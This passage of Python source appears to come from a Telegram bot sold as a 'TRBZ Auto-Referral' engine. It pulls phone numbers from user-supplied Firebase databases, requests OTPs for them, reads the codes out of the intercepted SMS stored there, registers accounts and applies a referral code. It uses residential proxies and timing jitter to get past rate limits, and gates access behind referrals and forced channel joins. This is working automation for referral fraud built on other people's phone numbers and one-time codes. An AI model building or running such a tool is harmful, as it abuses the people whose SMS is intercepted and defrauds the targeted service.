STARTING = set()
STARTING_LOCK = threading.Lock()
ST_LOCK = threading.Lock()
PHONE_LOCK = threading.Lock()
LAST_RESULT = {}

PERMANENT_STATUS = {"success", "already_matched", "already_other", "not_eligible"}

def inc(state, key, n=1):
    with ST_LOCK:
        state[key] = state.get(key, 0) + n

def is_phone_used(phone):
    r = one("SELECT status, attempts FROM used_phones WHERE phone=?", (phone,))
    if not r:
        return False
    if r["status"] in PERMANENT_STATUS:
        return True
    max_att = max(1, get_int("max_attempts", 3))
    if r["attempts"] >= max_att:
        return True
    return False

def mark_phone(phone, uid, status, ref_code="", reason=""):
    try:
        with PHONE_LOCK:
            r = one("SELECT attempts, status FROM used_phones WHERE phone=?", (phone,))
            if r:
                att = 100 if status in PERMANENT_STATUS else int(r["attempts"] or 1) + 1
                x("UPDATE used_phones SET ts=?, user_id=?, status=?, ref_code=?, attempts=?, last_reason=? WHERE phone=?",
                  (ts(), uid, status, ref_code, att, reason[:200], phone))
            else:
                att = 100 if status in PERMANENT_STATUS else 1
                x("INSERT INTO used_phones(phone, ts, user_id, status, ref_code, attempts, last_reason) "
                  "VALUES(?,?,?,?,?,?,?)",
                  (phone, ts(), uid, status, ref_code, att, reason[:200]))
    except Exception as e:
        log("err", f"mark_phone {phone}: {e}", uid)

# ───────────────────────────── USER HELPERS ─────────────────────────────
def user(uid):
    r = one("SELECT * FROM users WHERE id=?", (uid,))
    return dict(r) if r else None

def ensure_user(tg_user):
    uid = tg_user["id"]
    now = ts()
    u = user(uid)
    if not u:
        x("INSERT INTO users(id, username, first_name, joined_at, last_seen) VALUES(?,?,?,?,?)",
          (uid, tg_user.get("username", ""), tg_user.get("first_name", ""), now, now))
        return user(uid)
    x("UPDATE users SET username=?, first_name=?, last_seen=? WHERE id=?",
      (tg_user.get("username", ""), tg_user.get("first_name", ""), now, uid))
    return user(uid)

def is_admin(uid):
    if uid in ADMIN_IDS:
        return True
    return one("SELECT 1 FROM admins WHERE id=?", (uid,)) is not None

CH_CHECK_CACHE = {}
CH_CHECK_LOCK = threading.Lock()

def missing_channels(uid):
    if is_admin(uid):
        return []
    now = time.time()
    with CH_CHECK_LOCK:
        c = CH_CHECK_CACHE.get(uid)
        if c and c["until"] > now:
            return c["missing"]
    rows = q("SELECT * FROM channels WHERE paused=0")
    if not rows:
        with CH_CHECK_LOCK:
            CH_CHECK_CACHE[uid] = {"until": now + 20, "missing": []}
        return []
    def check(c):
        res = tg("getChatMember", chat_id=c["chat_id"], user_id=uid)
        if res is None:
            return None
        st = res.get("status")
        if st in ("creator", "administrator", "member"):
            return None
        if st == "restricted" and res.get("is_member"):
            return None
        return c
    missing = []
    with ThreadPoolExecutor(max_workers=min(4, len(rows))) as ex:
        for r in ex.map(check, rows):
            if r:
                missing.append(r)
    with CH_CHECK_LOCK:
        CH_CHECK_CACHE[uid] = {"until": now + 20, "missing": missing}
    return missing

def maybe_credit(uid):
    u = user(uid)
    if not u or u["ref_credited"] or not u["referrer_id"]:
        return 0
    rid = u["referrer_id"]
    if rid == uid:
        return 0
    ref = user(rid)
    if not ref or ref["banned"]:
        return 0

    with DB_LOCK:
        cur = CONN.execute("UPDATE users SET ref_credited=1 WHERE id=? AND ref_credited=0", (uid,))
        CONN.commit()
        changed = cur.rowcount
    if changed != 1:
        return 0

    x("INSERT INTO referral_events(new_user, referrer, ts, ref_code) VALUES(?,?,?,?)",
      (uid, rid, ts(), ref.get("trbz_ref", "") or get_setting("trbz_ref", "")))
    x("UPDATE users SET referrals=referrals+1, lifetime_referrals=lifetime_referrals+1 WHERE id=?",
      (rid,))

    req = max(1, get_int("req_refs", 3))
    hours = max(0.1, get_float("access_hours", 1.0))
    secs = int(hours * 3600)
    granted = 0

    with DB_LOCK:
        for _ in range(20):
            r = CONN.execute("SELECT referrals, access_until FROM users WHERE id=?", (rid,)).fetchone()
            if not r or r["referrals"] < req:
                break
            new_ref = r["referrals"] - req
            base = max(ts(), r["access_until"])
            CONN.execute("UPDATE users SET referrals=?, access_until=? WHERE id=?",
                         (new_ref, base + secs, rid))
            granted += 1
        CONN.commit()

    r = user(rid)
    if granted:
        try:
            send_message(rid,
                         f"🎉 <b>Referral Unlocked!</b>\n"
                         f"✅ A friend joined via your link.\n"
                         f"⏱ You received <b>+{hours}h</b> unlimited access.\n"
                         f"🔓 Access until: <b>{fmt_dt(r['access_until'])}</b>",
                         kb=user_menu_kb(rid))
        except Exception:
            pass
    else:
        try:
            need = max(0, req - r["referrals"])
            send_message(rid,
                         f"👥 <b>New referral counted!</b>\n"
                         f"📊 Progress: <b>{r['referrals']}/{req}</b>\n"
                         f"🏆 Lifetime: <b>{r['lifetime_referrals']}</b>\n"
                         f"Need <b>{need}</b> more to unlock <b>{hours}h</b> access.",
                         kb=K([[B("🟦 👥 Refer & Earn", "m:refer")]]))
        except Exception:
            pass
    return rid

def user_menu_kb(uid):
    rows = [
        [B("🟩 ➕ Add Firebase", "m:add"), B("🟩 📋 My Firebases", "m:list")],
        [B("🟩 🗑 Clear Firebases", "m:clear"), B("🟩 🚀 Start Engine", "m:start")],
        [B("🟥 🛑 Stop Engine", "m:stop"), B("🟦 📊 Status", "m:status")],
        [B("🟦 💎 My Referral Code", "m:refcode"), B("🟦 👥 Refer & Earn", "m:refer")],
        [B("🟦 ⚙️ Proxies", "m:prox"), B("🟦 🛟 Help", "m:help")],
    ]
    if is_admin(uid):
        rows.append([B("🟥 🛠 Admin Panel", "ad:home")])
    return K(rows)

def access_status_text(u):
    now = ts()
    if is_admin(u["id"]):
        return "🛡 Admin (unlimited)"
    if u["access_until"] > now:
        return f"🔓 Active — {fmt_dur(u['access_until'] - now)} left"
    return "🔒 Locked — refer friends to unlock"

def send_main(chat_id, uid, edit_mid=None):
    u = user(uid)
    if not u:
        send_message(chat_id, "❌ Session error. Send /start again.")
        return
    req = max(1, get_int("req_refs", 3))
    fb_count = one("SELECT COUNT(*) c FROM firebases WHERE submitted_by=?", (uid,))["c"]
    own_prox = PM.alive_count(uid) if PM else 0
    min_prox = get_int("min_proxies_user", 10)
    with JOBS_LOCK:
        j = JOBS.get(uid)
    running = bool(j and j["state"].get("running"))
    my_ref = u["trbz_ref"] or "❌ not set"
    text = (
        f"👋 <b>Welcome, {E(u['first_name'] or 'User')}</b>\n"
        f"🆔 <b>ID:</b> <code>{uid}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🔐 <b>Access:</b> {access_status_text(u)}\n"
        f"👥 <b>Bot referrals:</b> <b>{u['referrals']}/{req}</b> "
        f"· lifetime <b>{u['lifetime_referrals']}</b>\n"
        f"💎 <b>Your TRBZ code:</b> <code>{E(my_ref)}</code>\n"
        f"✅ <b>TRBZ refs counted:</b> <b>{u['own_ref_success']}</b> "
        f"❌ <b>failed:</b> {u['own_ref_fail']}\n"
        f"📡 <b>Firebases:</b> <b>{fb_count}</b>\n"
        f"🌐 <b>Your proxies alive:</b> <b>{own_prox}/{min_prox}+</b>\n"
        f"⚙️ <b>Engine:</b> {'🟢 running' if running else '⚪ idle'}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"💎 <b>TRBZ Auto-Referral Bot</b>\n"
        f"<i>Set your own TRBZ code, refer {req} friends → "
        f"{get_float('access_hours', 1)}h unlimited access.</i>\n"
        f"🛟 Support: {E(get_setting('owner_contact', '@brutaldeu'))}"
    )
    kb = user_menu_kb(uid)
    if edit_mid:
        edit_message(chat_id, edit_mid, text, kb=kb)
    else:
        send_message(chat_id, text, kb=kb)

def send_join_ui(chat_id, uid, missing):
    rows, lines = [], []
    for c in missing:
        title = c["title"] or c["chat_id"]
        lines.append(f"• <b>{E(title)}</b>")
        link = c["link"] or ""
        if not link and str(c["chat_id"]).startswith("@"):
            link = f"https://t.me/{str(c['chat_id'])[1:]}"
        if link:
            rows.append([U(f"📢 Join {title}", link)])
        else:
            rows.append([B(f"📢 {title}", "m:noop")])
    rows.append([B("🟩 ✅ I've Verified", "m:check")])
    send_message(
        chat_id,
        "🔐 <b>Force-Join Required</b>\n\n"
        "Join these channels first, then press <b>I've Verified</b>:\n"
        + "\n".join(lines),
        kb=K(rows),
    )

def require_access(chat_id, uid):
    if is_admin(uid):
        return True
    u = user(uid)
    if u and u["access_until"] > ts():
        return True
    req = max(1, get_int("req_refs", 3))
    hours = get_float("access_hours", 1.0)
    prog = u["referrals"] if u else 0
    send_message(
        chat_id,
        f"🔒 <b>Access Locked</b>\n\n"
        f"Refer <b>{req}</b> friends to unlock <b>{hours}h</b> unlimited access.\n"
        f"👥 Progress: <b>{prog}/{req}</b>\n\n"
        f"Share your personal referral link.",
        kb=K([[B("🟦 👥 Refer & Earn", "m:refer")],
              [B("🟩 🏠 Main Menu", "m:menu")]]),
    )
    return False

# ───────────────────────────── ADD FIREBASE / PROXY ─────────────────────────────
def handle_add_fb(uid, chat_id, text):
    if not require_access(chat_id, uid):
        return
    tokens = re.split(r"[\s,;]+", text.strip())
    added, other, selfd, bad = [], 0, 0, 0
    for t in tokens:
        t = t.strip().strip("<>\"'")
        if not t:
            continue
        u = norm_fb(t)
        if not u:
            bad += 1
            continue
        ex = one("SELECT * FROM firebases WHERE url=?", (u,))
        if ex:
            if ex["submitted_by"] != uid:
                other += 1
            else:
                selfd += 1
            continue
        x("INSERT INTO firebases(url, submitted_by, added_at) VALUES(?,?,?)",
          (u, uid, ts()))
        added.append(u)
    total = one("SELECT COUNT(*) c FROM firebases WHERE submitted_by=?", (uid,))["c"]
    msg = (
        f"📡 <b>Firebase Import</b>\n"
        f"✅ Added: <b>{len(added)}</b>\n"
        f"♻️ Already yours: {selfd}\n"
        f"🚫 Owned by another user: {other}\n"
        f"⚠️ Invalid: {bad}\n"
        f"📦 Your total: <b>{total}</b>"
    )
    if added:
        msg += "\n\n" + "\n".join(
            f"• <code>{E(short(u.rstrip('/'), 44))}</code>" for u in added[:8])
    send_message(
        chat_id, msg,
        kb=K([[B("🟩 📋 My Firebases", "m:list"), B("🟩 🚀 Start Engine", "m:start")],
              [B("🟦 🏠 Main Menu", "m:menu")]]),
    )

def _probe_and_update(added, uid, chat_id):
    alive_new = 0
    if added:
        with ThreadPoolExecutor(max_workers=min(10, len(added))) as ex:
            res = list(ex.map(lambda u: (u, probe_proxy(u)), added))
        for u, a in res:
            x("UPDATE proxies SET alive=? WHERE url=?", (1 if a else 0, u))
            if a:
                alive_new += 1
        PM.reload()
    user_alive = PM.alive_count(uid)
    min_prox = get_int("min_proxies_user", 10)
    msg = (
        f"🌐 <b>Proxy Probe Done</b>\n"
        f"✅ Probed: <b>{len(added)}</b> (alive: {alive_new})\n"
        f"👤 Your alive now: <b>{user_alive}</b> / min {min_prox}\n"
        f"🟢 Global alive pool: <b>{PM.alive_count()}</b>"
    )
    if user_alive < min_prox:
        msg += f"\n\n⚠️ You need at least <b>{min_prox}</b> alive proxies to start the engine."
    send_message(chat_id, msg, kb=K([[B("🟦 ⚙️ Proxies", "m:prox")],
                                     [B("🟩 🏠 Main Menu", "m:menu")]]))

def handle_add_proxy(uid, chat_id, text):
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    added, dup, bad = [], 0, 0
    for l in lines:
        n = normalize_proxy(l)
        if not n:
            bad += 1
            continue
        if one("SELECT 1 FROM proxies WHERE url=?", (n,)):
            dup += 1
            continue
        x("INSERT INTO proxies(url, owner_id, added_at, alive, fails) VALUES(?,?,?,0,0)",
          (n, uid, ts()))
        added.append(n)
    msg = (
        f"🌐 <b>Proxy Import</b>\n"
        f"✅ Added: <b>{len(added)}</b>\n"
        f"♻️ Duplicates: {dup}\n"
        f"⚠️ Invalid: {bad}"
    )
    send_message(chat_id, msg, kb=K([[B("🟦 ⚙️ Proxies", "m:prox")],
                                     [B("🟩 🏠 Main Menu", "m:menu")]]))
    if added:
        threading.Thread(target=_probe_and_update, args=(added, uid, chat_id),
                         daemon=True).start()

def show_fb_list(chat_id, uid, mid=None):
    rows = q("SELECT id, url FROM firebases WHERE submitted_by=? ORDER BY id DESC", (uid,))
    if not rows:
        text = "📭 <b>No firebases yet.</b>\nPress Add Firebase and send URLs line by line."
        kb = K([[B("🟩 ➕ Add Firebase", "m:add")], [B("🟦 🏠 Main Menu", "m:menu")]])
    else:
        text = f"📋 <b>Your Firebases ({len(rows)})</b>\n\n" + "\n".join(
            f"{i + 1}. <code>{E(r['url'].rstrip('/'))}</code>"
            for i, r in enumerate(rows[:20]))
        kbrows = [[B(f"🟥 Remove #{i + 1}", f"fb:del:{r['id']}")]
                  for i, r in enumerate(rows[:10])]
        kbrows.append([B("🟩 ➕ Add", "m:add"), B("🟩 🚀 Start", "m:start")])
        kbrows.append([B("🟦 🏠 Main Menu", "m:menu")])
        kb = K(kbrows)
    if mid:
        edit_message(chat_id, mid, text, kb=kb)
    else:
        send_message(chat_id, text, kb=kb)

# ───────────────────────────── ENGINE ─────────────────────────────
def render_progress(state, final=False):
    elapsed = int(time.time() - state.get("start", time.time()))
    m, s = divmod(elapsed, 60)
    spin = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"[int(time.time() * 2) % 10]
    active = state.get("active", {})
    al = []
    for ph, stage in list(active.items())[:3]:
        al.append(f"• +91{ph} — {stage}")
    if len(active) > 3:
        al.append(f"• +{len(active) - 3} more")
    act_txt = "\n".join(al) if al else "—"
    head = "🏁 <b>Engine Finished</b>" if final else f"{spin} <b>Engine Running</b>"
    return (
        f"{head}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📡 <b>Firebase:</b> <code>{E(short(state.get('fb', '-').rstrip('/'), 42))}</code>\n"
        f"💎 <b>Ref code:</b> <code>{E(state.get('ref', '-'))}</code>\n"
        f"🧭 <b>Phase:</b> {E(state.get('phase', '-'))}\n"
        f"⏱ <b>Elapsed:</b> {m}m {s}s\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 <b>Done:</b> {state.get('done', 0)}/{state.get('total', 0)}\n"
        f"✅ <b>Success:</b> {state.get('success', 0)}  ❌ <b>Failed:</b> {state.get('failed', 0)}\n"
        f"⏭ <b>Skipped:</b> {state.get('skipped', 0)}  📨 <b>OTP:</b> {state.get('otp', 0)}\n"
        f"🔄 <b>Active:</b>\n{act_txt}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🛑 Press Stop to abort."
    )

def device_task(fb_url, dev, uid, state, ev, cfg):
    phone = dev["phone"]
    cid = dev["cid"]
    ref = cfg["ref"]
    try:
        if ev.is_set():
            inc(state, "skipped")
            return
        with ST_LOCK:
            if phone in state.get("tried", set()):
                inc(state, "skipped")
                return
            state.setdefault("tried", set()).add(phone)
        if is_phone_used(phone):
            inc(state, "skipped")
            return

        with ST_LOCK:
            state["active"][phone] = "snapshot"
        last_key, sub = get_last_key(fb_url, cid)
        if ev.is_set():
            inc(state, "skipped")
            return

        time.sleep(random.uniform(cfg["jmin"], cfg["jmax"]))
        with ST_LOCK:
            state["active"][phone] = "requesting OTP"

        ok_req, st, js = request_otp_api(phone)
        if not ok_req:
            if st == 429:
                # rate limit — retryable, don't burn attempts as heavily
                mark_phone(phone, uid, "req_429", ref, "cf 1015 rate limit")
            else:
                mark_phone(phone, uid, f"req_fail_{st}", ref, str(js)[:160])
            inc(state, "failed")
            log("warn", f"OTP request fail +91{phone} {st} {str(js)[:180]}", uid)
            return

        with ST_LOCK:
            state["active"][phone] = "waiting OTP"
        cands, body = wait_for_otp(fb_url, cid, last_key, sub, cfg["otp_timeout"], ev, phone)
        if not cands:
            if ev.is_set():
                inc(state, "skipped")
                return
            mark_phone(phone, uid, "otp_timeout", ref, "no new sms in window")
            inc(state, "failed")
            log("warn", f"OTP timeout +91{phone}", uid)
            return

        inc(state, "otp")
        with ST_LOCK:
            state["active"][phone] = "verifying OTP"

        vst, vjs, token = verify_otp_api(phone, cands)
        if not token:
            mark_phone(phone, uid, "otp_invalid", ref, str(vjs)[:160])
            inc(state, "failed")
            log("warn", f"verify failed +91{phone} cands={cands} ({vst}) {str(vjs)[:200]}", uid)
            return

        with ST_LOCK:
            state["active"][phone] = "registering"
        rst, rjs, eligible = register_user(token)
        if not eligible:
            mark_phone(phone, uid, "not_eligible", ref, str(rjs)[:160])
            inc(state, "failed")
            log("warn", f"not eligible +91{phone} {str(rjs)[:200]}", uid)
            return

        with ST_LOCK:
            state["active"][phone] = "applying referral"
        ast, ajs, status = apply_referral_api(token, ref)

        if status in ("success", "already_matched"):
            mark_phone(phone, uid, status, ref, "")
            inc(state, "success")
            x("UPDATE users SET own_ref_success=own_ref_success+1 WHERE id=?", (uid,))
            if status == "already_matched":
                log("info", f"REFERRAL CONFIRMED (code already on account) +91{phone} ref={ref}", uid)
            else:
                log("info", f"REFERRAL COUNTED +91{phone} ref={ref}", uid)
        elif status in ("already_other", "not_eligible"):
            mark_phone(phone, uid, status, ref, str(ajs)[:160])
            inc(state, "failed")
            log("warn", f"permanent fail +91{phone} {status} {str(ajs)[:200]}", uid)
        else:
            mark_phone(phone, uid, "apply_fail", ref, str(ajs)[:160])
            inc(state, "failed")
            x("UPDATE users SET own_ref_fail=own_ref_fail+1 WHERE id=?", (uid,))
            log("warn", f"apply failed +91{phone} status={status} ({ast}) {str(ajs)[:240]}", uid)
    except Exception as e:
        inc(state, "failed")
        log("err", f"device_task +91{phone}: {e}", uid)
    finally:
        with ST_LOCK:
            state["active"].pop(phone, None)
            state["done"] = state.get("done", 0) + 1

def process_fb(fb_row, uid, state, ev, cfg):
    fb_url = fb_row["url"]
    with ST_LOCK:
        state["phase"] = "scanning firebase"
        state["fb"] = fb_url
    devs = extract_devices(fb_url, ev)
    if not devs:
        log("warn", f"no devices in {fb_url}", uid)
        with ST_LOCK:
            state["phase"] = "no devices found"
        return
    devs = devs[:cfg["max_per_fb"]]
    with ST_LOCK:
        state["total"] += len(devs)
        state["phase"] = f"processing {len(devs)} devices"
    workers = max(1, min(cfg["workers"], len(devs)))
    before_s = state.get("success", 0)
    before_d = state.get("done", 0)
    with ThreadPoolExecutor(max_workers=workers) as ex:
        futs = [ex.submit(device_task, fb_url, d, uid, state, ev, cfg) for d in devs]
        for f in as_completed(futs):
            try:
                f.result()
            except Exception as e:
                log("err", f"device future: {e}", uid)
    succ = state.get("success", 0) - before_s
    done = state.get("done", 0) - before_d
    x("UPDATE firebases SET runs=runs+1, processed=processed+?, success=success+? WHERE id=?",
      (done, succ, fb_row["id"]))

def job_run(uid, chat_id, msg_id, ev, state, cfg):
    started_at = ts()
    try:
        fbs = q("SELECT * FROM firebases WHERE submitted_by=? ORDER BY id", (uid,))
        for fb in fbs:
            if ev.is_set():
                break
            try:
                process_fb(fb, uid, state, ev, cfg)
            except Exception as e:
                log("err", f"fb {fb['url']}: {e}", uid)
                with ST_LOCK:
                    state["phase"] = f"error: {str(e)[:40]}"
        with ST_LOCK:
            state["phase"] = "finished"
    finally:
        with ST_LOCK:
            state["running"] = False
        LAST_RESULT[uid] = dict(state)
        try:
            x("INSERT INTO job_history(user_id, started, finished, fb_count, total, success, failed, skipped, ref_code) "
              "VALUES(?,?,?,?,?,?,?,?,?)",
              (uid, started_at, ts(), state.get("fb_count", 0),
               state.get("total", 0), state.get("success", 0),
               state.get("failed", 0), state.get("skipped", 0), cfg["ref"]))
        except Exception:
            pass
        time.sleep(0.2)
        edit_message(chat_id, msg_id, render_progress(state, final=True),
                     kb=K([[B("🟩 🏠 Main Menu", "m:menu"), B("🟦 📊 Status", "m:status")]]))
        u = user(uid)
        own = u["own_ref_success"] if u else 0
        send_message(chat_id,
                     f"🏁 <b>Job finished</b>\n"
                     f"✅ {state.get('success', 0)} successful · "
                     f"❌ {state.get('failed', 0)} failed · "
                     f"⏭ {state.get('skipped', 0)} skipped\n"
                     f"💎 Ref code: <code>{E(cfg['ref'])}</code>\n"
                     f"📊 Your TRBZ counted total: <b>{own}</b>",
                     kb=user_menu_kb(uid))
        with JOBS_LOCK:
            JOBS.pop(uid, None)

def check_user_proxies(uid):
    rows = q("SELECT url FROM proxies WHERE owner_id=?", (uid,))
    if not rows:
        return False, 0, [], 0
    urls = [r["url"] for r in rows]
    with ThreadPoolExecutor(max_workers=min(10, len(urls))) as ex:
        res = list(ex.map(lambda u: (u, probe_proxy(u)), urls))
    alive, dead = [], []
    for u, a in res:
        x("UPDATE proxies SET alive=? WHERE url=?", (1 if a else 0, u))
        if a:
            alive.append(u)
        else:
            dead.append(u)
    PM.reload()
    return len(alive) >= get_int("min_proxies_user", 10), len(alive), dead, len(urls)

def _start_engine_bg(uid, chat_id, ref, fb_count):
    """Background: proxy gate + create job. Poll loop stays responsive."""
    try:
        if get_int("require_proxy", 1) == 1:
            min_prox = get_int("min_proxies_user", 10)
            send_message(chat_id, f"🔍 <b>Checking your proxies (need {min_prox}+ alive)…</b>")
            ok, alive_c, dead, total = check_user_proxies(uid)
            if not ok:
                dead_txt = "\n".join(f"• <code>{E(mask_proxy(short(d, 55)))}</code>"
                                     for d in dead[:10])
                if len(dead) > 10:
                    dead_txt += f"\n• …and {len(dead) - 10} more"
                msg = (
                    f"⚠️ <b>Proxy Gate Blocked</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ Your alive: <b>{alive_c}</b>\n"
                    f"❌ Dead: <b>{len(dead)}</b>\n"
                    f"🎯 Minimum required: <b>{min_prox}</b>\n\n"
                    f"Add more alive residential proxies to start the engine."
                )
                if dead_txt:
                    msg += f"\n\n🔴 <b>Dead proxies:</b>\n{dead_txt}"
                send_message(chat_id, msg,
                             kb=K([[B("🟦 ⚙️ Proxies", "m:prox")],
                                   [B("🟩 🏠 Main Menu", "m:menu")]]))
                return
            send_message(chat_id, f"✅ Proxy gate passed: <b>{alive_c}</b> alive.")

        st = send_message(chat_id,
                          f"🟢 <b>Starting engine…</b>\nRef: <code>{E(ref)}</code>\nScanning {fb_count} firebase(s)…",
                          kb=K([[B("🟥 🛑 Stop Engine", "m:stop")]]))
        if not st:
            return
        x("UPDATE users SET last_start=? WHERE id=?", (ts(), uid))
        cfg = {
            "otp_timeout": max(5, get_int("otp_timeout", 30)),
            "workers": max(1, min(8, get_int("workers", 2))),
            "jmin": max(0.0, get_float("jitter_min", 1.0)),
            "jmax": max(0.0, get_float("jitter_max", 2.0)),
            "max_per_fb": max(1, get_int("max_per_fb", 100)),
            "ref": ref,
        }
        if cfg["jmax"] < cfg["jmin"]:
            cfg["jmax"] = cfg["jmin"]
        state = {
            "start": time.time(), "running": True, "fb": "-", "phase": "init",
            "total": 0, "done": 0, "success": 0, "failed": 0, "skipped": 0,
            "otp": 0, "active": {}, "ref": ref, "tried": set(), "fb_count": fb_count,
        }
        ev = threading.Event()
        with JOBS_LOCK:
            JOBS[uid] = {"event": ev, "state": state, "chat_id": chat_id,
                         "msg_id": st["message_id"], "thread": None}
        t = threading.Thread(target=job_run,
                             args=(uid, chat_id, st["message_id"], ev, state, cfg),
                             daemon=True)
        with JOBS_LOCK:
            JOBS[uid]["thread"] = t
        t.start()
    except Exception as e:
        log("err", f"_start_engine_bg {uid}: {e}", uid)
        send_message(chat_id, f"❌ Start error: {str(e)[:100]}", kb=user_menu_kb(uid))
    finally:
        with STARTING_LOCK:
            STARTING.discard(uid)

def start_engine(uid, chat_id):
    if not require_access(chat_id, uid):
        return
    with JOBS_LOCK:
        j = JOBS.get(uid)
        if j and j["state"].get("running"):
            send_message(chat_id, "⚠️ Engine is already running.", kb=user_menu_kb(uid))
            return
    with STARTING_LOCK:
        if uid in STARTING:
            send_message(chat_id, "⚠️ Start already in progress…", kb=user_menu_kb(uid))
            return
    u = user(uid)
    cooldown = get_int("start_cooldown", 10)
    if u and cooldown > 0 and ts() - (u.get("last_start") or 0) < cooldown:
        left = cooldown - (ts() - (u.get("last_start") or 0))
        send_message(chat_id, f"⏳ Cooldown — wait {left}s.", kb=user_menu_kb(uid))
        return
    ref = (u["trbz_ref"] or "").strip().upper() if u else ""
    if not ref:
        ref = get_setting("trbz_ref", "").strip().upper()
    if not ref:
        send_message(chat_id,
                     f"⚠️ <b>No referral code set.</b>\n\n"
                     f"Set your own code in <b>💎 My Referral Code</b>, "
                     f"or ask {E(get_setting('owner_contact', '@brutaldeu'))} to set a global one.",
                     kb=K([[B("🟦 💎 Set My Referral Code", "m:refcode")],
                           [B("🟦 🏠 Main Menu", "m:menu")]]))
        return
    fbs = q("SELECT * FROM firebases WHERE submitted_by=?", (uid,))
    if not fbs:
        send_message(chat_id, "📡 No firebases. Add first.",
                     kb=K([[B("🟩 ➕ Add Firebase", "m:add")], [B("🟦 🏠 Main Menu", "m:menu")]]))
        return

    with STARTING_LOCK:
        STARTING.add(uid)
    threading.Thread(target=_start_engine_bg, args=(uid, chat_id, ref, len(fbs)),
                     daemon=True).start()

def stop_engine(uid, chat_id):
    with JOBS_LOCK:
        j = JOBS.get(uid)
    if not j or not j["state"].get("running"):
        send_message(chat_id, "⚪ Engine is not running.", kb=user_menu_kb(uid))
        return
    j["event"].set()
    send_message(chat_id, "🛑 <b>Stopping engine…</b> finishing current tasks.",
                 kb=K([[B("🟦 🏠 Main Menu", "m:menu")]]))

def ticker():
    while True:
        time.sleep(4)
        with JOBS_LOCK:
            items = list(JOBS.items())
        for uid, j in items:
            try:
                if j["state"].get("running"):
                    edit_message(j["chat_id"], j["msg_id"],
                                 render_progress(j["state"]),
                                 kb=K([[B("🟥 🛑 Stop Engine", "m:stop")]]))
            except Exception:
                pass

# ───────────────────────────── ADMIN VIEWS ─────────────────────────────
def admin_home_kb():
    return K([
        [B("🟩 📊 Stats", "ad:stats"), B("🟩 👥 Users", "ad:users:0")],
        [B("🟦 🛡 Admins", "ad:admins"), B("🟦 📢 Channels", "ad:channels")],
        [B("🟩 📡 Firebases", "ad:fbs:0"), B("🟩 🌐 Proxies", "ad:proxies:0")],
        [B("🟨 ⚙️ Settings", "ad:settings"), B("🟨 🔎 Find User", "ad:find")],
        [B("🟦 📜 Logs", "ad:logs"), B("🟦 🩺 Diagnostics", "ad:diag")],
        [B("🟧 🧪 Test Firebase", "ad:testfb"), B("🟧 📤 Export", "ad:export")],
        [B("🟦 📱 Used Phones", "ad:phones:0"), B("🟦 👥 Referrals", "ad:refs:0")],
        [B("🟦 ⚡ Live Jobs", "ad:jobs"), B("🟥 📣 Broadcast", "ad:bcast")],
        [B("🟩 🏠 User Menu", "m:menu")],
    ])

def admin_home_view(chat_id, uid, mid=None):
    now = ts()
    total_users = one("SELECT COUNT(*) c FROM users")["c"]
    active = one("SELECT COUNT(*) c FROM users WHERE access_until>?", (now,))["c"]
    banned = one("SELECT COUNT(*) c FROM users WHERE banned=1")["c"]
    fbs = one("SELECT COUNT(*) c FROM firebases")["c"]
    px = one("SELECT COUNT(*) c FROM proxies")["c"]
    alive = PM.alive_count() if PM else 0
    chs = q("SELECT * FROM channels")
    active_ch = len([c for c in chs if not c["paused"]])
    refs = one("SELECT COUNT(*) c FROM referral_events")["c"]
    with JOBS_LOCK:
        jobs = len([1 for j in JOBS.values() if j["state"].get("running")])
    ref = get_setting("trbz_ref", "") or "❌ not set"
    text = (
        f"👑 <b>ADMIN PANEL</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Users: <b>{total_users}</b> · 🔓 Active: <b>{active}</b> · 🚫 Banned: <b>{banned}</b>\n"
        f"📡 Firebases: <b>{fbs}</b>\n"
        f"🌐 Proxies: <b>{alive}/{px}</b> alive\n"
        f"📢 Channels: <b>{active_ch}/{len(chs)}</b> active\n"
        f"👥 Referral events: <b>{refs}</b>\n"
        f"⚙️ Running jobs: <b>{jobs}</b>\n"
        f"💎 Global TRBZ ref: <code>{E(ref)}</code>\n"
        f"🎯 Min proxies/user: <b>{get_int('min_proxies_user', 10)}</b>\n"
        f"📨 OTP debug: {'🟩 ON' if get_setting('otp_debug', '0') == '1' else '🟥 OFF'}\n"
        f"🛠 Maintenance: {'🟥 ON' if get_setting('maintenance', '0') == '1' else '🟩 OFF'}\n"
        f"🔌 Require proxy: {'🟩 ON' if get_int('require_proxy', 1) == 1 else '🟥 OFF'}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📞 Contact: {E(get_setting('owner_contact', '@brutaldeu'))}"
    )
    if mid:
        edit_message(chat_id, mid, text, kb=admin_home_kb())
    else:
        send_message(chat_id, text, kb=admin_home_kb())

def admin_stats_view(chat_id, uid, mid=None):
    now = ts()
    today = now - 86400
    text = (
        f"📊 <b>DETAILED STATS</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 Total users: <b>{one('SELECT COUNT(*) c FROM users')['c']}</b>\n"
        f"🆕 Joined 24h: <b>{one('SELECT COUNT(*) c FROM users WHERE joined_at>?', (today,))['c']}</b>\n"
        f"🔓 Active access: <b>{one('SELECT COUNT(*) c FROM users WHERE access_until>?', (now,))['c']}</b>\n"
        f"🚫 Banned: <b>{one('SELECT COUNT(*) c FROM users WHERE banned=1')['c']}</b>\n"
        f"👥 Referral events: <b>{one('SELECT COUNT(*) c FROM referral_events')['c']}</b>\n"
        f"👥 Referral events 24h: <b>{one('SELECT COUNT(*) c FROM referral_events WHERE ts>?', (today,))['c']}</b>\n"
        f"📡 Firebases: <b>{one('SELECT COUNT(*) c FROM firebases')['c']}</b>\n"
        f"📱 Used phones: <b>{one('SELECT COUNT(*) c FROM used_phones')['c']}</b>\n"
        f"✅ Total TRBZ successes: <b>{one('SELECT COALESCE(SUM(success),0) s FROM firebases')['s']}</b>\n"
        f"✅ Own ref successes: <b>{one('SELECT COALESCE(SUM(own_ref_success),0) s FROM users')['s']}</b>\n"
        f"❌ Own ref fails: <b>{one('SELECT COALESCE(SUM(own_ref_fail),0) s FROM users')['s']}</b>\n"
